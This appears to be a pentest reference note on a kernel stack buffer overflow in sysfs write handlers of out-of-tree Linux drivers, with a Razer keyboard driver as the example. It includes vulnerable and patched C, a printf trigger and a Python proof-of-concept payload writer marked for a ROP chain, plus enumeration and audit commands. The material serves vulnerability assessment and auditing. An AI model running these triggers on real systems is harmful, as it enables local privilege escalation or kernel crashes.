# Linux Kernel Driver sysfs Buffer Overflow

Third-party kernel modules exposing writable `sysfs` attribute files — LPE when write handler uses user-controlled values to compute `memcpy` length into fixed-size kernel stack buffer w/o bounds validation. Common in device drivers accepting structured data (LED frames, color profiles, firmware blobs) where user-supplied start/stop indices determine copy lengths.

## Indicators

- Third-party/out-of-tree kernel modules loaded (`/proc/modules` taint flag; `modinfo` w/o `intree: Y`)
- Writable sysfs attribute files owned/writable by non-root users/groups (`0660`, `0220`, `0666`; groups `plugdev`, `input`)
- Driver source: user-controlled arithmetic feeding `memcpy` size w/ no upper-bound check
- `CONFIG_FORTIFY_SOURCE` absent or Mode 0 (kernel <= 5.11, checks outer struct bounds only)

---

## Variant 1: User-Controlled Arithmetic on start/stop Indices

```c
// VULNERABLE: user controls start_col, stop_col
row_length = ((stop_col + 1) - start_col) * 3;
memcpy(&report.arguments[5], rgb_data, row_length);  // overflow when row_length > 75

// SAFE: bounds check before memcpy
size = ((user_byte_stop + 1) - user_byte_start) * multiplier;
if (size > (sizeof(report.arguments) - offset)) return -EINVAL;
memcpy(&fixed_buffer[offset], user_data, size);
```

| Kernel | `CONFIG_FORTIFY_SOURCE` | Behavior |
|---|---|---|
| <= 5.11 | Mode 0 | Checks outer struct only; overflow within struct silently succeeds → LPE |
| >= 5.18 | Mode 1 | Checks inner member; `fortify_panic()` → kernel crash → DoS |

```bash
# Trigger: start_col=0x00, stop_col=0x19 → row_length = 26*3 = 78, exceeds 75-byte limit
printf '\x00\x00\x19AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA' \
    > /sys/bus/hid/devices/<hid-device>/matrix_custom_frame
```

---

## Variant 2: HID Peripheral Driver (Razer Keyboard)

`razer_attr_write_matrix_custom_frame`: parses binary payload, extracts `row_id`/`start_col`/`stop_col`, computes `row_length` for `memcpy` into `razer_report.arguments` (80B stack buffer). `stop_col=0x1A` → `row_length = 27*3 = 81 > 75`.

```c
static ssize_t razer_attr_write_matrix_custom_frame(
    struct device *dev, struct device_attribute *attr,
    const char *buf, size_t count)
{
    struct razer_report report = {0};
    unsigned char row_id    = buf[offset++];
    unsigned char start_col = buf[offset++];
    unsigned char stop_col  = buf[offset++];
    unsigned char row_length = ((stop_col + 1) - start_col) * 3;  /* no bounds check */
    /* downstream: memcpy(&report.arguments[5], rgb_data, row_length) */
    /* OVERFLOW when row_length > 75 */
}
```

```python
import struct
row_id = b'\x00'; start_col = b'\x00'; stop_col = b'\x1a'  # 26 → 81 bytes
rgb_data = b'\x41' * 81  # replace with ROP for LPE
payload = row_id + start_col + stop_col + rgb_data
with open('/sys/bus/hid/drivers/razerkbd/<device>/matrix_custom_frame', 'wb') as f:
    f.write(payload)
```

Same handler code in sibling drivers (mice, headsets) from same codebase — if one affected, audit all.

---

## Validation

```bash
# Find out-of-tree modules
for mod in $(lsmod | awk 'NR>1{print $1}'); do
    modinfo "$mod" 2>/dev/null | grep -q 'intree:.*Y' || echo "Out-of-tree: $mod"
done

# Find writable sysfs files
find /sys/bus/hid/devices/ -type f -writable 2>/dev/null
find /sys/ -maxdepth 6 -type f \( -perm -020 -o -perm -002 \) 2>/dev/null

# FORTIFY_SOURCE status
grep CONFIG_FORTIFY_SOURCE /boot/config-$(uname -r)
zcat /proc/config.gz 2>/dev/null | grep FORTIFY_SOURCE

# Source audit: find memcpy w/ user-derived lengths
grep -rn 'memcpy.*arguments\|stop_col\|start_col\|row_length' drivers/hid/
grep -rn 'DEVICE_ATTR\|__ATTR.*0[2367]' drivers/hid/
```

---

## Key Takeaways

- Third-party kernel modules (gaming peripherals, hw monitoring, virtualization helpers) far less audited than mainline but execute w/ identical kernel privileges
- Writable sysfs attrs (`0660`, `0220`) expose kernel code paths directly to unprivileged local users — enumerate during LPE assessment
- User-controlled arithmetic (subtraction/multiplication on `start`/`stop` bytes) feeding `memcpy` size = classic kernel overflow pattern
- Multiple drivers in same project share vulnerable handler code — audit all siblings
- `CONFIG_FORTIFY_SOURCE` Mode 1 converts LPE → DoS; Mode 0 + absent = exploitable; always check target kernel config
